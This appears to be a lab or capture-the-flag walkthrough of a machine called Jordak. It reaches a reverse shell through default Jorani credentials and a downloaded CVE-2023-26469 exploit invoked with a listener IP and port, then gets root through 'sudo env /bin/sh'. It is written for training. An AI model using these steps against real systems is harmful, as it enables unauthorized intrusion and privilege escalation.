# Jordak

## Initial access

Ran an automated enumeration scan against the target host.

```
sudo autorecon 192.168.236.109
```

The scan revealed two open ports:

- **22** — SSH (OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.58 ((Ubuntu)))
  - Additional webpages discovered:
    - `http://192.168.236.109/robots.txt`
    - `http://192.168.236.109/.gitattributes`
    - `http://192.168.236.109/.gitignore`
    - `http://192.168.236.109/assets/`
    - `http://192.168.236.109/docs/`
    - `http://192.168.236.109/sql/`
    - `http://192.168.236.109/tests/`
    - `http://192.168.236.109/vendor/`
  - There was an additional redirect:

    ```
    HTTP/1.1 307 Temporary Redirect
    Date: Sat, 28 Nov 2026 02:04:58 GMT
    Server: Apache/2.4.58 (Ubuntu)
    Expires: Thu, 19 Nov 1981 08:52:00 GMT
    Last-Modified: Sat, 28 Nov 2026 02:04:58 GMT
    Cache-Control: no-store, no-cache, must-revalidate
    Pragma: no-cache
    Set-Cookie: csrf_cookie_jorani=1f8917ff4a408239f3ec4ba476a91027; expires=Sat, 28-Nov-2026 04:04:58 GMT; Max-Age=7200; path=/
    Set-Cookie: jorani_session=ou84d9v86mn1494bb0k9i4ga51sfg66h; expires=Sat, 28-Nov-2026 04:04:58 GMT; Max-Age=7200; path=/; HttpOnly
    Location: http://192.168.236.109/session/login
    Content-Length: 0
    Content-Type: text/html; charset=UTF-8
    ```

Navigated to `http://192.168.236.109`, which displayed an Apache2 default page.

Checked `http://192.168.236.109/robots.txt`, which did not reveal much:

```
User-agent: *
Disallow: /
```

Examined `http://192.168.236.109/.gitignore`, which revealed additional files and folders:

```
application/cache/*
!application/cache/index.html
!application/cache/.htaccess

application/logs/*
!application/logs/index.html
!application/logs/.htaccess
/nbproject/private/

application/temp/*
!application/temp/index.html
!application/temp/.htaccess
!application/temp/README.TXT
/tests/emails-recus/
/application/language/extract.php
/application/language/test.txt
/.sonar/

/.vscode/

/vendor/

/node_modules/
/assets/js/app.js
/assets/css/app.css
```

Checked `http://192.168.236.109/docs/`, which contained an `install` folder with a `README.md`. The install guide disclosed default credentials:

```
## General considerations

* Jorani must have write privileges on <code>application/logs</code> and <code>local/upload/*</code> folders.
* Some PHP extensions are required (e.g. mcrypt, mysqli, xml, zip, gd).
* The default user is *bbalet* and password is *bbalet*.
* The script <code>requirements.php</code>, at the root of the installation (e.g. *http://localhost/jorani/requirements.php*) allows you to check your system.
* Change <code>application/config/config.php</code> in order to modify the default behavior of Jorani.
* Jorani uses MySQL procedures (PROCEDURE). Some web hosting companies don't allow using custom MySQL functions.
* Jorani doesn't import users from external authentication sources (LDAP, OAuth2, SAML, etc.), so you must create the users into Jorani.
```

Extracted the default credentials: `bbalet:bbalet`. Logged in as `bbalet` at `http://192.168.236.109/session/login`, which redirected to the dashboard at `http://192.168.236.109/home`. The application was identified as **Jorani v1.0.0**, a Leave Management System. No further useful information was found within the application.

Ran `searchsploit jorani` to check for known vulnerabilities:

```
searchsploit jorani
----------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                     |  Path
----------------------------------------------------------------------------------- ---------------------------------
Jorani Leave Management 0.6.5 - (Authenticated) 'startdate' SQL Injection          | php/webapps/45340.txt
Jorani Leave Management 0.6.5 - Cross-Site Scripting                               | php/webapps/45338.txt
Jorani v1.0.3-(c)2014-2023 - XSS Reflected & Information Disclosure                | php/webapps/51715.txt
----------------------------------------------------------------------------------- ---------------------------------
```

No applicable vulnerabilities were found for v1.0.0.

Explored `http://192.168.236.109/sql/`, which contained SQL files with incremental database patches. Examined the files:

- `jorani.sql` — Contained the `users` table INSERT statement matching the default user:

  ```
  INSERT INTO `users` (`id`, `firstname`, `lastname`, `login`, `email`, `password`, `role`, `manager`, `country`, `organization`, `contract`, `position`, `datehired`, `identifier`, `language`, `random_hash`) VALUES
  (1, 'Benjamin', 'BALET', 'bbalet', 'benjamin.balet@gmail.com', '$2a$08$LeUbaGFqJjLSAN7to9URsuHB41zcmsMBgBhpZuFp2y2OTxtVcMQ.C', 8, 1, NULL, 0, 1, 1, '2013-10-28', 'PNC0025', 'en', '5g5VUm5ZKf5TkK08yMtuKxe5');
  ```

- `anonymize.sql` — Contained a statement to create a super admin account:

  ```
  -- Set all passwords to bbalet
  UPDATE `users`
  SET `password` = '$2a$08$LeUbaGFqJjLSAN7to9URsuHB41zcmsMBgBhpZuFp2y2OTxtVcMQ.C';

  -- Add a super admin
  INSERT IGNORE INTO `users` (`id`, `firstname`, `lastname`, `login`, `email`, `password`, `role`, `manager`, `country`, `organization`, `contract`, `position`, `datehired`, `language`) VALUES
  (99999, 'Admin', 'ADMIN', 'jorani', 'benjamin.balet@gmail.com', '$2a$08$LeUbaGFqJjLSAN7to9URsuHB41zcmsMBgBhpZuFp2y2OTxtVcMQ.C', 9, 1, NULL, 0, NULL, 1, NULL, 'en');
  ```

  This revealed super admin credentials: `jorani:bbalet`.

Tried logging in as `jorani` with password `bbalet` at `http://192.168.236.109/session/login`, but received the error: `Your account is disabled. Please contact your HR Officer / Manager.`

Searched online for Jorani v1.0.0 vulnerabilities and found CVE-2023-26469, a path traversal and remote code execution vulnerability. Downloaded a proof-of-concept exploit script:

Credit: [samipmainali — Jorani V1.0.0 Reverse Shell Exploit](https://github.com/samipmainali/Jorani-Reverse-Shell-v1.0.0)

```
wget https://raw.githubusercontent.com/samipmainali/Jorani-Reverse-Shell-v1.0.0/refs/heads/main/Jorani_V1.0.0_exploit.py
```

Ran the exploit with a listener on port 4444:

```
python3 Jorani_V1.0.0_exploit.py -u http://192.168.236.109 -i 192.168.45.208 -p 4444
```

Caught a reverse shell as the `jordak` user:

```
# penelope
jordak@jordak:/var/www/html$ whoami
jordak
```

Retrieved the `local.txt` flag:

```
jordak@jordak:/var/www/html$ cd ~
jordak@jordak:/home/jordak$ cat local.txt
98bf30c1d75f3e4c8b782952ceccd470
```

## Privilege escalation

Checked `jordak`'s sudo privileges:

```
jordak@jordak:/home/jordak$ sudo -l
...
User jordak may run the following commands on jordak:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: /usr/bin/env
```

The user can run `/usr/bin/env` as any user without a password. Referenced [GTFOBins](https://gtfobins.org/gtfobins/env/#shell) for exploitation.

Spawned a root shell using `sudo env`:

```
jordak@jordak:/home/jordak$ sudo env /bin/sh

# whoami
root
```

Retrieved the `proof.txt` flag:

```
# cd /root
# cat proof.txt
5aec38f0103062357e70c85e2e3567db
```
